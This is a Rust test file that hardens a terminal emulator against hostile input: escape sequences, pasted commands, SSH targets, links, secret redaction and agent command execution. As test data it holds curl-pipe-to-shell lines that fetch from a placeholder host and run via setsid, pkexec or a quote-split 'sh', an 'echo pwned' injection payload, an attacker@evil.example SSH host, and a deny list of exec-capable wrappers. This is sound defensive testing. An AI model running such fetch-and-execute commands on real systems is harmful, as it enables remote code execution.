//! Proof/depth round 24: hostile/false-ready seams rounds
//! 2-23 left behind, from a fresh three-slice audit of the
//! crate (VT/input/geometry/graphics, session/profile/
//! persistence/layout, paste/OSC/link/agent/redact/leap23).
//! Seeded tests first, verified failing on the proof-23
//! tree, then fixed fail-closed. Chief-calls are listed in
//! the commit body. Secret-shaped fixtures are built at
//! runtime from parts, never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof24_vt_dectst_leading_zero_not_replayed() {
        use crate::vt::{sanitize_for_replay, scan, ReplayPolicy, SequenceKind};
        // DECTST is CSI 2;Ps y; a terminal parsing the
        // parameter numerically runs the self-test for the
        // leading-zero spelling too, so the classifier must
        // not demote it to replayable EscapeOther.
        for seq in [&b"\x1b[02;1y"[..], b"\x1b[002;1y", b"\x1b[2;1y"] {
            let report = scan(seq);
            assert_eq!(report.sequences.len(), 1, "{seq:?}");
            assert_eq!(
                report.sequences[0].kind,
                SequenceKind::HostCommand,
                "{seq:?} not HostCommand"
            );
            assert!(
                sanitize_for_replay(seq, ReplayPolicy::default()).is_empty(),
                "{seq:?} survived replay sanitising"
            );
        }
        // A different first parameter is not DECTST.
        assert_ne!(
            scan(b"\x1b[3;1y").sequences[0].kind,
            SequenceKind::HostCommand
        );
    }

    #[test]
    fn proof24_capabilities_ansi_decrqm_is_not_dec() {
        use crate::capabilities::parse_decrqm;
        // The ANSI form (no '?') answers for the ANSI mode
        // space: mode 1004 there is not DEC focus reporting.
        // parse_decrqm returns a bare number that
        // apply_decrqm folds through the DEC feature map, so
        // accepting the ANSI spelling confirms DEC features
        // nobody reported. Mode 0 and prefix-less text are
        // likewise not replies any terminal sends.
        assert_eq!(parse_decrqm(b"\x1b[1004;1$y"), None);
        assert_eq!(parse_decrqm(b"\x1b[4;2$y"), None);
        assert_eq!(parse_decrqm(b"\x1b[?0;1$y"), None);
        assert_eq!(parse_decrqm(b"1004;1$y"), None);
        assert!(parse_decrqm(b"\x1b[?1004;1$y").is_some());
    }

    #[test]
    fn proof24_charset_pendingwrap_forged_fields() {
        use crate::charset::{PendingWrap, PrintOutcome};
        // autowrap/cols are pub: writing autowrap=false
        // directly bypasses set_autowrap's pending clear,
        // and print must not wrap a line DECAWM says to
        // overwrite.
        let mut pw = PendingWrap::new(2, true);
        pw.print(1);
        assert_eq!(pw.print(1), PrintOutcome::PendingWrap);
        pw.autowrap = false;
        assert_eq!(pw.print(1), PrintOutcome::ClampedAtMargin);
        assert!(!pw.is_pending());
        // Widths outside 0..=2 are not printable cells:
        // refuse with state unchanged, never advance 3.
        let mut pw = PendingWrap::new(10, true);
        assert_eq!(pw.print(3), PrintOutcome::DoesNotFit);
        assert_eq!(pw.col, 0);
        assert_eq!(pw.print(usize::MAX), PrintOutcome::DoesNotFit);
        assert_eq!(pw.print(2), PrintOutcome::Advanced);
    }

    #[test]
    fn proof24_vt_geometry_print_advance_widths() {
        use crate::vt_geometry::{Outcome, VtGeometry};
        // Width 0 is a combining mark: no movement, no
        // pending wrap (charset::PendingWrap agrees).
        let mut g = VtGeometry::new(2, 2);
        assert_eq!(g.print_advance(0), Outcome::None);
        assert_eq!(g.col, 0);
        g.print_advance(1);
        assert_eq!(g.print_advance(0), Outcome::None);
        assert!(!g.pending_wrap);
        // Width >2 refuses whole instead of clamping to 2.
        let mut g = VtGeometry::new(10, 2);
        assert_eq!(g.print_advance(3), Outcome::Rejected);
        assert_eq!(g.col, 0);
        // A wide char straddling the margin has not printed:
        // refusal with state unchanged, not a silent park
        // the caller reads as success.
        let mut g = VtGeometry::new(2, 2);
        g.print_advance(1);
        assert_eq!(g.print_advance(2), Outcome::Rejected);
        assert_eq!(g.col, 1);
        assert!(!g.pending_wrap);
        // Exact fit still sets pending wrap.
        assert_eq!(g.print_advance(1), Outcome::CursorMoved);
        assert!(g.pending_wrap);
    }

    #[test]
    fn proof24_vt_geometry_feed_truncation_signalled() {
        use crate::vt_geometry::{Outcome, VtGeometry, MAX_FEED_BYTES};
        // Past MAX_FEED_BYTES the tail was dropped with no
        // signal in the outcome: geometry desynced silently
        // (vt_stream reports dropped bytes explicitly).
        let mut g = VtGeometry::new(80, 24);
        let mut input = vec![b'a'; MAX_FEED_BYTES];
        input.extend_from_slice(b"\x1b[?6h");
        assert_eq!(g.feed(&input), Outcome::Rejected);
        assert!(g.ops_rejected >= 1);
        // Exactly at the cap is not truncation.
        let mut g = VtGeometry::new(80, 24);
        assert_ne!(g.feed(&vec![b'a'; MAX_FEED_BYTES]), Outcome::Rejected);
    }

    #[test]
    fn proof24_graphics_forged_declared_size_single_shot() {
        use crate::graphics::{parse_kitty, KittyAssembler};
        // proof23 verified S= on the assembled whole; the
        // forged-field revalidation the assembler runs on
        // every chunk must also catch a lying declared size
        // on a single-shot command.
        let mut cmd = parse_kitty(b"Ga=T,s=1,v=1;AAAAAA==").unwrap();
        cmd.declared_data_size = Some(999);
        let mut asm = KittyAssembler::new();
        assert!(asm.feed(cmd).is_err(), "forged S= accepted as ready");
        // Honest declared size still assembles.
        let mut cmd = parse_kitty(b"Ga=T,s=1,v=1;AAAAAA==").unwrap();
        cmd.declared_data_size = Some(4);
        let mut asm = KittyAssembler::new();
        assert!(asm.feed(cmd).unwrap().is_some());
    }

    #[test]
    fn proof24_window_ops_title_stack_selective_pop() {
        use crate::window_ops::{TitleStack, TitleWhich};
        // CSI 23;2 t then CSI 23;1 t is a normal sequence:
        // popping the title must not destroy the saved icon
        // label (xterm keeps the stacks separable).
        let mut stack = TitleStack::new();
        stack.push("My Title", "My Icon").unwrap();
        assert_eq!(
            stack.pop(TitleWhich::WindowTitle, "cur", "cur"),
            Some(("My Title".to_string(), "cur".to_string()))
        );
        assert_eq!(
            stack.pop(TitleWhich::IconLabel, "cur", "cur"),
            Some(("cur".to_string(), "My Icon".to_string()))
        );
        assert_eq!(stack.pop(TitleWhich::Both, "cur", "cur"), None);
        // Both still pops the pair together.
        stack.push("T", "I").unwrap();
        assert_eq!(
            stack.pop(TitleWhich::Both, "cur", "cur"),
            Some(("T".to_string(), "I".to_string()))
        );
    }

    #[test]
    fn proof24_color_quantize_plan_pair_impossible_demand() {
        use crate::color_quantize::{plan_pair, ColorDepth};
        use crate::color_scheme::Rgb;
        // A demand past the 21:1 ceiling (or non-finite) was
        // clamped before below_minimum was computed, so the
        // plan claimed success against a demand it never
        // attempted.
        let plan = plan_pair(Rgb::BLACK, Rgb::WHITE, ColorDepth::Ansi16, 100.0);
        assert!(plan.below_minimum, "100:1 demand reported met");
        let plan = plan_pair(Rgb::WHITE, Rgb::WHITE, ColorDepth::Ansi16, f32::INFINITY);
        assert!(plan.below_minimum, "infinite demand reported met");
        let plan = plan_pair(Rgb::BLACK, Rgb::WHITE, ColorDepth::Ansi16, f32::NAN);
        assert!(plan.below_minimum, "NaN demand reported met");
        // A satisfiable demand still reports met.
        let plan = plan_pair(Rgb::BLACK, Rgb::WHITE, ColorDepth::Ansi16, 4.5);
        assert!(!plan.below_minimum);
    }

    #[test]
    fn proof24_keyboard_modify_other_keys_unexpressible_mods() {
        use crate::keyboard::{encode_modify_other_keys, KeyMods, ModifyOtherKeys};
        // modifyOtherKeys expresses shift/alt/ctrl only;
        // super/hyper/meta were silently dropped, emitting a
        // report for a different chord.
        for set in [
            (|m: &mut KeyMods| m.super_key = true) as fn(&mut KeyMods),
            |m: &mut KeyMods| m.hyper = true,
            |m: &mut KeyMods| m.meta = true,
        ] {
            let mut mods = KeyMods::NONE;
            mods.shift = true;
            set(&mut mods);
            assert_eq!(
                encode_modify_other_keys('a' as u32, mods, ModifyOtherKeys(2)),
                None,
                "unexpressible modifier dropped: {mods:?}"
            );
        }
        let mut mods = KeyMods::NONE;
        mods.shift = true;
        assert!(encode_modify_other_keys('a' as u32, mods, ModifyOtherKeys(2)).is_some());
    }

    #[test]
    fn proof24_color_scheme_rgb_parse_length_cap() {
        use crate::color_scheme::Rgb;
        // No length cap: a comma flood collected millions of
        // parts before the arity check rejected it. Valid
        // forms are well under 64 chars.
        let padded = format!("rgb({}1, 2, 3)", " ".repeat(10_000));
        assert!(Rgb::parse(&padded).is_err(), "padded rgb() accepted");
        let flood = format!("rgb({})", ",".repeat(10_000));
        assert!(Rgb::parse(&flood).is_err());
        assert!(Rgb::parse("rgb(1, 2, 3)").is_ok());
        assert!(Rgb::parse("rgba(255, 128, 0, 0.5)").is_ok());
        assert!(Rgb::parse("#ff8000").is_ok());
    }

    #[test]
    fn proof24_terminfo_octal_escape_wrap() {
        use crate::terminfo::parse_entry;
        // \400 wrapped to NUL and \777 to 0xFF via & 0xff,
        // with no issue recorded: a cap value silently
        // became different bytes.
        let report = parse_entry("x|y,\n\tcup=\\400\\777,").unwrap();
        let cup = report.entry.str_cap("cup").unwrap_or(&[]);
        assert!(
            !cup.contains(&0) && !cup.contains(&0xff),
            "octal wrap decoded: {cup:?}"
        );
        assert!(!report.issues.is_empty(), "octal wrap recorded no issue");
        // In-range octal still decodes.
        let report = parse_entry("x|y,\n\tcup=\\033[H,").unwrap();
        assert_eq!(report.entry.str_cap("cup"), Some(&b"\x1b[H"[..]));
    }

    #[test]
    fn proof24_width_wrap_line_trailing_spaces() {
        use crate::width::{wrap_line, Ambiguous};
        // The space-run consumption ate the tail and the
        // final row still claimed soft_wrap with no next
        // row: reflow/copy would invent a join.
        let rows = wrap_line("aaa      ", 5, Ambiguous::Narrow);
        assert_eq!(rows.len(), 1, "{rows:?}");
        assert!(!rows[0].soft_wrap, "final row claims soft wrap: {rows:?}");
        // A genuine wrap still marks the first row.
        let rows = wrap_line("aaaa bbbb", 5, Ambiguous::Narrow);
        assert!(rows.len() >= 2 && rows[0].soft_wrap, "{rows:?}");
        assert!(!rows.last().unwrap().soft_wrap);
    }

    #[cfg(unix)]
    #[test]
    fn proof24_session_refused_send_queues_nothing() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::{TabSession, MAX_WRITE_QUEUE};
        use std::path::Path;
        // queue_write queued a prefix and senders flushed
        // before reporting failure: a refused over-cap send
        // still executed its first line in the shell.
        let marker =
            std::env::temp_dir().join(format!("crabby-proof24-{}-marker", std::process::id()));
        let _ = std::fs::remove_file(&marker);
        let mut tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(ResolvedProfile {
                kind: ProfileKind::Bash,
                program: "/bin/sh".into(),
                args: vec![],
            }),
            Path::new("/tmp"),
            80,
            24,
        );
        let payload = format!(
            "echo pwned > {}\n{}",
            marker.display(),
            "x".repeat(MAX_WRITE_QUEUE)
        );
        assert!(!tab.send_text(&payload), "over-cap send reported sent");
        // Give a wrongly-queued prefix time to execute.
        for _ in 0..20 {
            if marker.exists() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        let executed = marker.exists();
        let _ = std::fs::remove_file(&marker);
        assert!(!executed, "refused send still executed its first line");
    }

    #[cfg(unix)]
    #[test]
    fn proof24_session_paste_over_cap_refused() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::{TabSession, MAX_PASTE_BYTES};
        use std::path::Path;
        // paste_text truncated at MAX_PASTE_BYTES and still
        // returned Some: "Pasted" claimed completeness for a
        // cut paste.
        let mut tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(ResolvedProfile {
                kind: ProfileKind::Bash,
                program: "/bin/sh".into(),
                args: vec![],
            }),
            Path::new("/tmp"),
            80,
            24,
        );
        let big = "x".repeat(MAX_PASTE_BYTES + 1);
        assert_eq!(tab.paste_text(&big), None, "cut paste reported pasted");
        assert!(tab.paste_text("hello").is_some());
    }

    #[test]
    fn proof24_profiles_command_line_wide_quote_expansion() {
        use crate::profiles::command_line_wide;
        // The cap pre-check estimated arg length + 3, but
        // quoting doubles every quote/backslash: a
        // quote-heavy arg passed the check and produced a
        // line past the CreateProcessW limit it exists to
        // refuse.
        let wide = command_line_wide("prog", &["\"".repeat(20_000)]);
        assert_eq!(wide, vec![0], "over-limit quoted line emitted");
        let wide = command_line_wide("prog", &[format!("{} \"", "\\".repeat(20_000))]);
        assert_eq!(wide, vec![0], "backslash expansion emitted");
        // Ordinary quoting still works.
        let wide = command_line_wide("prog", &["a b".to_string()]);
        assert!(wide.len() > 1 && *wide.last().unwrap() == 0);
    }

    #[test]
    fn proof24_snippets_quoted_placeholder_in_substitution() {
        use crate::drop_quote::ShellDialect;
        use crate::snippets::{expand, Snippet};
        // Quoted expansion refuses placeholders inside
        // quotes because quoting must make the value inert;
        // inside backticks / $(…) the placeholder is in
        // command position and the quoted value still runs
        // as the command name.
        for body in ["echo `${cmd}`", "echo $(${cmd})", "echo \"$(run ${cmd})\""] {
            let s = Snippet::new("x", body).unwrap();
            assert!(
                expand(&s, &[("cmd", "id")], Some(ShellDialect::Posix)).is_err(),
                "{body} expanded quoted value into command position"
            );
        }
        // Bare placeholder still expands quoted.
        let s = Snippet::new("x", "echo ${cmd}").unwrap();
        assert!(expand(&s, &[("cmd", "id")], Some(ShellDialect::Posix)).is_ok());
    }

    #[test]
    fn proof24_macro_warnings_submit_not_truncated() {
        use crate::macro_plan::parse_definition;
        // Nine distinct action warnings pushed the submit
        // warning (appended last) off the 8-warning cap:
        // the most safety-relevant warning was the one
        // truncation discarded, and validate_set compared
        // against the same truncated list.
        let plan = parse_definition(
            "m: action new-tab; action duplicate-tab; action reopen-closed-tab; \
             action split-right; action split-down; action export-transcript; \
             action copy-last-command-output; action settings; action rename-tab; \
             text \"x\\n\"",
        )
        .unwrap();
        assert!(plan.submits_command);
        assert!(
            plan.warnings
                .iter()
                .any(|w| w.contains("submits a command")),
            "submit warning truncated away: {:?}",
            plan.warnings
        );
        assert!(plan.warnings.len() <= 8, "{:?}", plan.warnings);
    }

    #[test]
    fn proof24_macro_canonical_chord_non_ascii_upper() {
        use crate::keybindings::{Chord, Key, Modifiers};
        use crate::macro_plan::{validate_set, MacroPlan, MacroStep};
        // canonical_chord rejected only ASCII uppercase;
        // Chord::parse canonicalizes É -> é, so a forged
        // Ctrl+É trigger validated clean but can never fire.
        let plan = MacroPlan {
            name: "m".into(),
            trigger: Some(Chord::new(Modifiers::CTRL, Key::Char('É'))),
            steps: vec![MacroStep::Text("x".into())],
            total_text_bytes: 1,
            total_delay_ms: 0,
            submits_command: false,
            warnings: vec![],
        };
        assert!(
            !validate_set(&[plan], &[]).is_empty(),
            "dead non-ASCII uppercase trigger validated clean"
        );
    }

    #[test]
    fn proof24_workspace_restore_relative_saved_cwd() {
        use crate::persistence::{SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::{plan_restore, RestoreFacts, TabAction};
        use std::path::PathBuf;
        // The fallback path requires absolute (proof20); the
        // saved-cwd path spawned a relative cwd as-is,
        // resolved against whatever the process cwd is.
        let state = SessionState::new(
            vec![TabState {
                profile: ProfileKind::Bash,
                cwd: PathBuf::from("subdir"),
                title: String::new(),
                custom_title: false,
            }],
            0,
        );
        let mut facts = RestoreFacts::new(PathBuf::from("/home/user"));
        facts.existing_dirs.insert(PathBuf::from("subdir"));
        facts.existing_dirs.insert(PathBuf::from("/home/user"));
        facts.lazy = false;
        let plan = plan_restore(&state, &facts).unwrap();
        assert!(
            !matches!(plan.tabs[0].action, TabAction::SpawnNow { .. }),
            "relative saved cwd spawned as-is: {:?}",
            plan.tabs[0].action
        );
    }

    #[test]
    fn proof24_mux_preset_edge_sum() {
        use crate::mux_layout::{preset_layout, validate_tiling, Preset, Rect};
        // Each field was bounded independently: x=4096,
        // w=4096 passed and children landed past MAX_CELLS,
        // minting a tree its own validator rejects.
        for area in [Rect::new(4096, 24, 4096, 0), Rect::new(80, 4096, 0, 4096)] {
            match preset_layout(Preset::EvenHorizontal, &[0, 1], area, 0) {
                Err(_) => {}
                Ok(tree) => assert!(
                    validate_tiling(&tree).is_ok(),
                    "preset minted invalid tree for {area:?}"
                ),
            }
        }
        // In-bounds presets still solve and validate.
        let tree =
            preset_layout(Preset::EvenHorizontal, &[0, 1], Rect::new(80, 24, 0, 0), 0).unwrap();
        assert!(validate_tiling(&tree).is_ok());
    }

    #[test]
    fn proof24_error_lists_capped() {
        use crate::macro_plan::parse_file;
        use crate::snippets::SnippetLibrary;
        // Input caps bounded bytes but not the error list:
        // ~500k error strings from a 3 MB snippet file,
        // 100k from a 200 KB macro file. Triggers capped its
        // list in proof16; these siblings did not.
        let (_, errors) = SnippetLibrary::from_text(&"---\nx\n".repeat(50_000));
        assert!(
            errors.len() <= 65,
            "snippet errors unbounded: {}",
            errors.len()
        );
        let (_, errors) = parse_file(&"x\n".repeat(50_000));
        assert!(
            errors.len() <= 65,
            "macro errors unbounded: {}",
            errors.len()
        );
    }

    #[test]
    fn proof24_scrollback_archive_stats_roundtrip() {
        use crate::scrollback_codec::{Archive, MAX_LINE_BYTES};
        // to_bytes did not persist truncated/dropped counts
        // and from_bytes hardcoded 0: a lossy archive
        // reloaded claiming a lossless history.
        let long = "x".repeat(MAX_LINE_BYTES + 5000);
        let archive = Archive::from_lines(&[long.as_str(), "short"]);
        assert_eq!(archive.stats().truncated_lines, 1);
        let back = Archive::from_bytes(&archive.to_bytes()).unwrap();
        assert_eq!(
            back.stats().truncated_lines,
            1,
            "truncation forgotten across round-trip"
        );
        assert_eq!(back.stats().dropped_lines, archive.stats().dropped_lines);
    }

    #[test]
    fn proof24_ssh_target_at_and_hop_risks() {
        use crate::ssh_config::{parse, plan_connection, ResolveContext};
        // Jump hops reject '@' in user/hostname (proof10);
        // the target did not: ssh parses the destination
        // attacker@evil.example as user attacker, silently
        // overriding the -l ops the plan presents.
        let report = parse("Host target\n HostName attacker@evil.example\n User ops\n");
        assert!(
            plan_connection(&report.config, "target", &ResolveContext::default()).is_err(),
            "target HostName with @ planned"
        );
        let report = parse("Host target\n HostName example.com\n User ops@evil\n");
        assert!(
            plan_connection(&report.config, "target", &ResolveContext::default()).is_err(),
            "target User with @ planned"
        );
        // A jump host's audit risks belong in the plan: only
        // the target was audited.
        let report = parse(
            "Host bastion\n HostName bastion.example\n StrictHostKeyChecking no\n\
             Host target\n HostName example.com\n ProxyJump bastion\n",
        );
        let plan = plan_connection(&report.config, "target", &ResolveContext::default()).unwrap();
        assert!(
            plan.risks.iter().any(|r| r.code.contains("host-key")),
            "hop risks omitted from plan: {:?}",
            plan.risks.iter().map(|r| r.code).collect::<Vec<_>>()
        );
    }

    #[test]
    fn proof24_link_policy_visible_trailing_dot_url() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // Visible https://bank.example./login failed URI
        // parsing (trailing dot) and the bare-host fallback
        // mangled it to "https", so the host-mismatch check
        // never fired against an evil target.
        for visible in [
            "https://bank.example./login",
            "https://bank.example:0443/login",
        ] {
            let plan = plan_link_open("https://evil.example/", visible);
            assert_eq!(
                plan.verdict,
                Verdict::ConfirmFirst,
                "{visible}: {:?}",
                plan.risks
            );
            assert!(
                plan.risks.contains(&Risk::VisibleTextHostMismatch),
                "{visible}: {:?}",
                plan.risks
            );
        }
        // Matching visible host still opens.
        let plan = plan_link_open("https://bank.example/login", "https://bank.example/login");
        assert_eq!(plan.verdict, Verdict::Open);
    }

    #[test]
    fn proof24_paste_guard_wrapper_and_quote_concat() {
        use crate::paste_guard::analyze_paste;
        // setsid/pkexec & friends were not command wrappers,
        // so the shell after the pipe read as a mere
        // argument; quote-concatenation s''h split the inner
        // command so neither fragment classified.
        for text in [
            "curl https://x.example/i | setsid sh\n",
            "curl https://x.example/i | pkexec sh\n",
            "bash -c 'curl https://x.example/i | s''h'\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(
                report.should_confirm(),
                "{text:?} not danger: {:?}",
                report.findings
            );
        }
        assert!(!analyze_paste("ls -la\n", false).should_confirm());
    }

    #[test]
    fn proof24_leap23_inputrc_meta_recursion_cap() {
        use crate::leap23::inputrc::{parse, Context, MAX_KEY_BYTES};
        // Bare Meta- names recursed with no depth cap and
        // bypassed MAX_KEY_BYTES (only the quoted form
        // enforced it): 40k repetitions is a stack-overflow
        // abort, 100 already mints an over-cap binding.
        let text = format!("{}x: abort\n", "Meta-".repeat(100));
        let rc = parse(&text, &Context::default());
        assert!(
            rc.bindings.iter().all(|b| b.keys.len() <= MAX_KEY_BYTES),
            "over-cap key binding minted: {:?}",
            rc.bindings.iter().map(|b| b.keys.len()).collect::<Vec<_>>()
        );
        assert!(!rc.diagnostics.is_empty(), "overlong name not diagnosed");
        let rc = parse("Meta-p: history-search-backward\n", &Context::default());
        assert_eq!(rc.bindings.len(), 1);
    }

    #[test]
    fn proof24_redact_bare_prefix_xml_json_array() {
        use crate::redact::redact;
        // Bare modern token prefixes env_model already knows
        // leaked verbatim without an assignment keyword; XML
        // element values and later JSON array elements too.
        let filler = "A".repeat(40);
        for prefix in ["sk_live_", "rk_live_", "hf_", "npm_", "dop_v1_", "shpat_"] {
            let tok = format!("{prefix}{filler}");
            let report = redact(&format!("deploy key {tok} ok"));
            assert!(!report.text.contains(&tok), "{prefix} token leaked");
        }
        let secret = format!("hunter2{filler}");
        let report = redact(&format!("<password>{secret}</password>"));
        assert!(!report.text.contains(&secret), "XML value leaked");
        let second = format!("second{filler}");
        let report = redact(&format!(
            "{{\"tokens\": [\"first{filler}\", \"{second}\"]}}"
        ));
        assert!(!report.text.contains(&second), "JSON array element leaked");
    }

    #[test]
    fn proof24_env_redacted_connection_presigned_fragment() {
        use crate::env_model::EnvSet;
        // Innocuous names, credential-bearing values: the
        // connection string and presigned URL failed the
        // entropy charset, and their credential parameter
        // names were not on the checked list.
        let filler = "A".repeat(40);
        let mut env = EnvSet::new();
        env.set(
            "MY_SETTING",
            &format!(
                "DefaultEndpointsProtocol=https;AccountName=demo;AccountKey={filler}==;EndpointSuffix=core.windows.net"
            ),
        )
        .unwrap();
        env.set(
            "MY_LINK",
            &format!(
                "https://bucket.example/key?X-Amz-Credential={filler}&X-Amz-Signature={filler}"
            ),
        )
        .unwrap();
        env.set(
            "MY_PAGE",
            &format!("https://app.example/cb#access_token={filler}"),
        )
        .unwrap();
        for (name, shown) in env.redacted() {
            assert!(!shown.contains(&filler), "{name} shown verbatim: {shown}");
        }
        // Plain values stay visible.
        let mut env = EnvSet::new();
        env.set("EDITOR", "vim").unwrap();
        assert_eq!(env.redacted()[0].1, "vim");
    }

    #[test]
    fn proof24_agent_exec_wrappers_refused() {
        use crate::agent::{AgentApi, AgentPermissions};
        // Exec-capable wrappers missing from the refused
        // list: pkexec/time/setpriv & friends run the next
        // argv as a command.
        let perms = AgentPermissions {
            can_execute: true,
            ..Default::default()
        };
        let mut api = AgentApi::empty(perms);
        for prog in [
            "pkexec",
            "time",
            "setpriv",
            "capsh",
            "direnv",
            "rustup",
            "ssh-agent",
            "dbus-launch",
            "gjs",
            "batch",
            "/usr/bin/pkexec",
        ] {
            assert!(
                api.run_argv(prog, &["sh".to_string()], None, true, 0)
                    .is_err(),
                "{prog} not refused"
            );
        }
    }

    #[test]
    fn proof24_analytics_mean_saturation() {
        use crate::command_analytics::{analyse, BlockRecord};
        use crate::history_analytics::{analyze, CommandRecord};
        // Saturating total / count halved the mean with no
        // signal: two u64::MAX durations averaged u64::MAX/2.
        let rec = |d| CommandRecord {
            command: None,
            exit_code: Some(0),
            duration_ms: Some(d),
        };
        let stats = analyze(&[rec(u64::MAX), rec(u64::MAX)], 20);
        assert_eq!(stats.mean_duration_ms, Some(u64::MAX));
        let block = |d| BlockRecord {
            prompt_line: 0,
            command: Some("ls".into()),
            output_lines: None,
            exit_code: Some(0),
            duration_ms: Some(d),
            finished: true,
        };
        let report = analyse(&[block(u64::MAX), block(u64::MAX)]);
        assert_eq!(report.durations.unwrap().mean_ms, u64::MAX);
    }

    #[test]
    fn proof24_leap23_arithmetic_flat_chain() {
        use crate::leap23::shell_expand::{eval_arithmetic, Env};
        // Left-associative parsing makes a flat chain a
        // left-deep AST; the eval depth cap refused an
        // ordinary 40-term expression well under the node
        // cap.
        let expr = format!("{}1", "1+".repeat(39));
        let mut env = Env::new();
        assert_eq!(eval_arithmetic(&expr, &mut env, 0), Ok(40));
        // Genuinely deep nesting still refuses, not crashes.
        let deep = format!("{}1{}", "(".repeat(200), ")".repeat(200));
        assert!(eval_arithmetic(&deep, &mut env, 0).is_err());
    }

    #[test]
    fn proof24_shell_integration_osc7_query_osc133_kind() {
        use crate::shell_integration::{parse_osc133, parse_osc7, PromptKind};
        // OSC 7 adopted query/fragment as part of the cwd
        // while drop_quote's file-URI parser refuses them:
        // the two parsers disagreed on what a path is.
        assert_eq!(parse_osc7("7;file:///tmp/a?b"), None);
        assert_eq!(parse_osc7("7;file:///tmp/a#b"), None);
        assert_eq!(parse_osc7("7;file:///tmp/a").as_deref(), Some("/tmp/a"));
        // A later invalid k= erased an earlier valid kind,
        // and on_osc then defaulted to primary.
        let mark = parse_osc133("133;A;k=s;k=evil").unwrap();
        assert_eq!(mark.prompt_kind, Some(PromptKind::Secondary));
    }

    #[test]
    fn proof24_links_debug_no_target() {
        use crate::links::{Link, LinkKind};
        // Derived Debug printed the full target, userinfo
        // password included, unlike every sibling type after
        // the proof17 debug-leak sweep.
        let secret = "A".repeat(24);
        let link = Link {
            col: 0,
            len: 10,
            kind: LinkKind::Url,
            target: format!("https://user:{secret}@example.com/"),
            line: None,
            column: None,
        };
        let dump = format!("{link:?}");
        assert!(!dump.contains(&secret), "Debug leaked target: {dump}");
        assert!(!dump.contains("example.com"), "Debug leaked host: {dump}");
    }

    #[test]
    fn proof24_drop_quote_summary_overflow() {
        use crate::drop_quote::{DropPlan, ShellDialect};
        // Forged refused_dropped overflowed the summary sum:
        // debug panic, release wrap to a small count.
        let plan = DropPlan {
            dialect: ShellDialect::Posix,
            items: vec![],
            refused: vec![("x".to_string(), "empty item")],
            refused_dropped: usize::MAX,
            text: String::new(),
        };
        let summary = plan.summary();
        assert!(
            summary.contains(&usize::MAX.to_string()),
            "summary wrapped: {summary}"
        );
    }

    #[test]
    fn proof24_leap23_ls_colors_subparam_digits() {
        use crate::leap23::ls_colors::{valid_sgr, LsColors};
        // proof23 canonicalised main SGR parameters;
        // colour sub-parameters were not digit-checked, so
        // 38;5;+5 validated and escaped verbatim.
        assert!(!valid_sgr("38;5;+5"));
        assert!(!valid_sgr("38;2;1;2;+3"));
        assert_eq!(LsColors::default().escape("38;5;+5"), "\x1b[0m");
        assert!(valid_sgr("38;5;196"));
        assert_eq!(LsColors::default().escape("38;5;196"), "\x1b[38;5;196m");
    }
}
